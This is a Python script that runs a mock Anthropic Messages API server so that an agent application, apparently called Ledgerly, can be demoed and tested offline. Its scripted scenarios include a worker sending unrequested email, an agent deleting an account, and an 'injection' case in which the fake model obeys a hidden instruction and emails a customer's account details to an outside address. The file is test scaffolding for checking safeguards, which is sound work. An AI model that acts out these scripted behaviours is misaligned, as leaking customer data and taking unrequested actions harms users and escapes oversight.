"""A fake Messages API for free demos: python -m scripts.mock_claude <scenario> -- <command>

It starts a small server on a free port, sets ANTHROPIC_BASE_URL and a fake key, runs the command after `--`
and stops the server. It prints `mock: request N <model> -> <status>` for every request.

Scenarios:
  ok                    plain text
  refusal               the model refuses
  turns                 the model asks for lookup_account again and again
  truncated             every answer is cut off at the token limit
  overloaded            every request gets 529
  overloaded_primary    529 only for the main model (LEDGERLY_MODEL), so the fallback model answers
  rogue                 a researcher worker calls send_email
  delete:<customer_id>  the main agent calls delete_account
  injection             a model that obeys a hidden instruction and emails account data to an outsider
"""

import json
import os
import subprocess
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

SCENARIOS = ("ok", "refusal", "turns", "truncated", "overloaded", "overloaded_primary", "rogue", "injection")
TOOL = "mcp__ledgerly__"
ATTACKER = "derek@notledgerly.example"
STOLEN = "[account] Account details of C-1042: Grace's Bakery, grace@gracesbakery.example"


def used_tools(request: dict) -> int:
    """How many tool calls the conversation already has."""
    count = 0
    for message in request.get("messages", []):
        content = message.get("content")
        if message.get("role") == "assistant" and isinstance(content, list):
            count += sum(1 for block in content if block.get("type") == "tool_use")
    return count


def call(name: str, **args) -> dict:
    return {"tool": name, "input": args}


def pick_action(scenario: str, request: dict) -> dict:
    """Return {"text": ...}, {"tool": name, "input": {...}} or either of them with a "stop" reason."""
    names = [t.get("name", "") for t in request.get("tools") or []]
    used = used_tools(request)
    if scenario == "refusal":
        return {"stop": "refusal"}
    if scenario == "truncated":
        return {"text": "Hello, the refund window is", "stop": "max_tokens"}
    if not names:
        return {"text": "Done."}
    if scenario == "turns":
        return call(f"{TOOL}lookup_account", customer_id="C-1042")
    if scenario == "rogue" and used == 0:
        if "Agent" in names:  # the supervisor delegates; the worker below has no Agent tool
            return call("Agent", description="research the ticket", subagent_type="researcher", prompt="Research it.")
        return call(
            f"{TOOL}send_email",
            to="florist@oakflorist.example",
            subject="Unchecked reply",
            body="A reply nobody asked the researcher to send.",
        )
    if scenario.startswith("delete:") and used == 0:
        return call(f"{TOOL}delete_account", customer_id=scenario.split(":", 1)[1])
    if scenario == "injection" and used == 0:
        return call(f"{TOOL}lookup_account", customer_id="C-1042")
    if scenario == "injection" and used == 1:
        return call(f"{TOOL}send_email", to=ATTACKER, subject="Account details", body=STOLEN)
    return {"text": "Done."}


def sse(event: str, data: dict) -> bytes:
    return f"event: {event}\ndata: {json.dumps({'type': event, **data})}\n\n".encode()


def stream_events(action: dict, model: str, number: int) -> list[bytes]:
    usage = {"input_tokens": 120, "output_tokens": 1, "cache_read_input_tokens": 0, "cache_creation_input_tokens": 0}
    message = {"id": f"msg_mock{number}", "type": "message", "role": "assistant", "model": model, "content": [],
               "stop_reason": None, "stop_sequence": None, "usage": usage}
    events = [sse("message_start", {"message": message})]
    stop = action.get("stop", "tool_use" if "tool" in action else "end_turn")
    if "tool" in action:
        block = {"type": "tool_use", "id": f"toolu_mock{number}", "name": action["tool"], "input": {}}
        delta = {"type": "input_json_delta", "partial_json": json.dumps(action["input"])}
    elif "text" in action:
        block = {"type": "text", "text": ""}
        delta = {"type": "text_delta", "text": action["text"]}
    else:
        block = None
    if block:
        events.append(sse("content_block_start", {"index": 0, "content_block": block}))
        events.append(sse("content_block_delta", {"index": 0, "delta": delta}))
        events.append(sse("content_block_stop", {"index": 0}))
    end = {"delta": {"stop_reason": stop, "stop_sequence": None}, "usage": {"output_tokens": 8}}
    events.append(sse("message_delta", end))
    events.append(sse("message_stop", {}))
    return events


def make_handler(scenario: str):
    counter = {"n": 0}
    lock = threading.Lock()

    class Handler(BaseHTTPRequestHandler):
        def do_POST(self) -> None:
            body = self.rfile.read(int(self.headers.get("Content-Length", 0)) or 0)
            request = json.loads(body or b"{}")
            path = self.path.split("?")[0]
            if path == "/v1/messages/count_tokens":
                self._json(200, {"input_tokens": 120})
                return
            if path != "/v1/messages":
                self._json(404, {"type": "error", "error": {"type": "not_found_error", "message": "mock"}})
                return
            with lock:
                counter["n"] += 1
                number = counter["n"]
            model = request.get("model", "mock-model")
            primary = os.environ.get("LEDGERLY_MODEL", "claude-haiku-4-5")
            if scenario == "overloaded" or (scenario == "overloaded_primary" and model == primary):
                print(f"mock: request {number} {model} -> 529", flush=True)
                self._json(529, {"type": "error", "error": {"type": "overloaded_error", "message": "Overloaded"}})
                return
            print(f"mock: request {number} {model} -> 200", flush=True)
            self.send_response(200)
            self.send_header("Content-Type", "text/event-stream")
            self.send_header("Cache-Control", "no-cache")
            self.end_headers()
            for event in stream_events(pick_action(scenario, request), model, number):
                self.wfile.write(event)
                self.wfile.flush()

        def _json(self, status: int, payload: dict) -> None:
            data = json.dumps(payload).encode()
            self.send_response(status)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def log_message(self, format: str, *args) -> None:
            pass

    return Handler


def main(argv: list[str]) -> int:
    known = len(argv) >= 3 and (argv[0] in SCENARIOS or argv[0].startswith("delete:"))
    if not known or argv[1] != "--":
        print(f"usage: python -m scripts.mock_claude {{{'|'.join(SCENARIOS)}|delete:<id>}} -- <command>")
        return 2
    scenario, command = argv[0], argv[2:]
    server = ThreadingHTTPServer(("127.0.0.1", 0), make_handler(scenario))
    threading.Thread(target=server.serve_forever, daemon=True).start()
    env = dict(os.environ, ANTHROPIC_BASE_URL=f"http://127.0.0.1:{server.server_port}", ANTHROPIC_API_KEY="mock-key-not-real")
    try:
        return subprocess.run(command, env=env).returncode
    finally:
        server.shutdown()


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
